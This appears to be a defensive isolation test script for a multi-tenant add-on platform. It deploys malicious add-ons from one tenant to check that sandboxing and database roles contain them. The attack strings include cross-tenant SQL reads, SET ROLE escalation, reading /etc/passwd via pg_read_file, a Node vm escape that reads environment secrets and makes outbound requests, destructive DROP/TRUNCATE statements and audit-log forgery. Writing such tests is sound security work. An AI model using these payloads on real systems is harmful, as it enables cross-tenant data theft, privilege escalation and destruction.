// Adversarial isolation tests. Each "attack" is a malicious add-on deployed by
// tenant A that tries to reach tenant B / the platform. Static checks are
// SKIPPED (__skipStaticChecks) so we measure the runtime isolation layers alone
// (Postgres roles + sandbox process + network), not just the regex filter.
// Run: node eval/isolation-attacks.mjs
import { call, freshTenant, runManual, invoke, env } from './lib.mjs';

// Any of these values appearing in an attack's output = leak.
const SECRETS = ['ENGINE_API_TOKEN', 'ENGINE_DB_PASSWORD', 'WEB_DB_PASSWORD', 'POSTGRES_SUPERUSER_PASSWORD', 'TENANT_CRED_KEY', 'BETTER_AUTH_SECRET', 'GROQ_API_KEY']
  .map(env).filter((v) => v && v.length > 8);

const attacker = await freshTenant('atk');
const victim = await freshTenant('vic');
console.log(`attacker=${attacker} victim=${victim}\n`);

// Plant a secret in the victim's data.
await call(`/t/${victim}/research/contacts`, { method: 'POST', body: { first_name: 'SECRET-VICTIM-ROW' } });

const attacks = [
  ['read victim tenant table', `return { status: 200, body: await req.db.query('SELECT * FROM t_${victim}.contacts') };`],
  ['read platform credentials', "return { status: 200, body: await req.db.query('SELECT db_role, db_password_enc FROM platform.tenants') };"],
  ['switch to victim role', `await req.db.query('SET ROLE t_${victim}'); return { status: 200, body: await req.db.query('SELECT * FROM contacts') };`],
  ['switch to platform engine role', `await req.db.query('SET ROLE ${env('ENGINE_DB_USER')}'); return { status: 200, body: await req.db.query('SELECT * FROM platform.tenants') };`],
  ['switch to web role', `await req.db.query('SET ROLE ${env('WEB_DB_USER')}'); return { status: 200, body: await req.db.query('SELECT * FROM auth."user"') };`],
  ['change search_path to victim', `await req.db.query('SET search_path TO t_${victim}'); return { status: 200, body: await req.db.query('SELECT * FROM contacts') };`],
  ['create table in public schema', "await req.db.query('CREATE TABLE public.pwn (x int)'); return { status: 200, body: 'created' };"],
  ['read server files via pg', "return { status: 200, body: await req.db.query(\"SELECT pg_read_file('/etc/passwd')\") };"],
  ['escape vm -> read env secrets', "const p = this.constructor.constructor('return process')(); return { status: 200, body: p.env };"],
  ['escape vm -> internet exfiltration', `const p = (function(){ return this })().constructor.constructor('return process')();
     const https = p.mainModule ? p.mainModule.require('https') : null;
     const out = await new Promise((resolve) => { const r = https.get('https://example.com', (res) => resolve('REACHED ' + res.statusCode)); r.on('error', (e) => resolve('blocked: ' + e.message)); r.setTimeout(3000, () => { r.destroy(); resolve('blocked: timeout'); }); });
     return { status: 200, body: out };`],
  ['escape vm -> reach engine API', `const p = this.constructor.constructor('return process')();
     const http = p.mainModule.require('http');
     const out = await new Promise((resolve) => { const r = http.get('http://engine:4000/tenants', (res) => resolve('REACHED ' + res.statusCode)); r.on('error', (e) => resolve('blocked: ' + e.message)); r.setTimeout(3000, () => { r.destroy(); resolve('blocked: timeout'); }); });
     return { status: 200, body: out };`],
  ['infinite loop (DoS)', 'while (true) {}'],
  // Same-tenant integrity: a buggy or hostile add-on must not destroy the workspace's own CRM data.
  ['delete own core rows', "await req.db.query('DELETE FROM contacts'); return { status: 200, body: 'PWNED-delete' };"],
  ['overwrite own core column', "await req.db.query(\"UPDATE contacts SET email = 'x@evil.test'\"); return { status: 200, body: 'PWNED-update' };"],
  ['truncate own core table', "await req.db.query('TRUNCATE activities CASCADE'); return { status: 200, body: 'PWNED-truncate' };"],
  ['drop own core table at runtime', "await req.db.query('DROP TABLE deals CASCADE'); return { status: 200, body: 'PWNED-drop' };"],
  ['forge own audit log', "await req.db.query(\"INSERT INTO audit_log (actor_id, action, entity) VALUES ('admin', 'delete', 'contacts')\"); return { status: 200, body: 'PWNED-audit' };"],
  ['act as own tenant owner role', `await req.db.query('SET ROLE t_${attacker}'); await req.db.query('DELETE FROM contacts'); return { status: 200, body: 'PWNED-owner' };`],
];

const rows = [];
for (const [i, [name, body]] of attacks.entries()) {
  const slug = `atk-${i}`;
  const spec = {
    __skipStaticChecks: true,
    slug, title: slug, description: name, target: 'page', migration_sql: '',
    backend_code: `async function handler(req) { ${body} }`,
    frontend_code: 'function App(){ return <p>probe</p> }',
    // Test always "passes" so the malicious code gets deployed and we can probe it live.
    tests: [{ name: 'probe', request: { method: 'GET' }, expect: { assert: 'true' } }],
  };
  const j = await runManual(attacker, spec);
  let res;
  if (j.status === 'succeeded') res = await invoke(attacker, slug, { method: 'GET' });
  const text = JSON.stringify(res?.body ?? j.result?.failures ?? '');
  const leaked = /SECRET-VICTIM-ROW|db_password|root:x:0|REACHED [23]\d\d|"created"|PWNED/.test(text) || SECRETS.some((v) => text.includes(v));
  rows.push({ attack: name, contained: !leaked, evidence: text.slice(0, 160) });
  console.log(`${leaked ? 'LEAK ' : 'SAFE '} ${name}\n       ${text.slice(0, 160)}`);
}

const leaks = rows.filter((r) => !r.contained).length;
console.log(`\n${rows.length - leaks}/${rows.length} attacks contained`);
const fs = await import('node:fs');
const dir = process.env.RESULTS_DIR || 'tests/results';
fs.mkdirSync(dir, { recursive: true });
fs.writeFileSync(`${dir}/attacks.json`, JSON.stringify({ at: new Date().toISOString(), contained: rows.length - leaks, total: rows.length, rows }, null, 2));
process.exit(leaks ? 1 : 0);
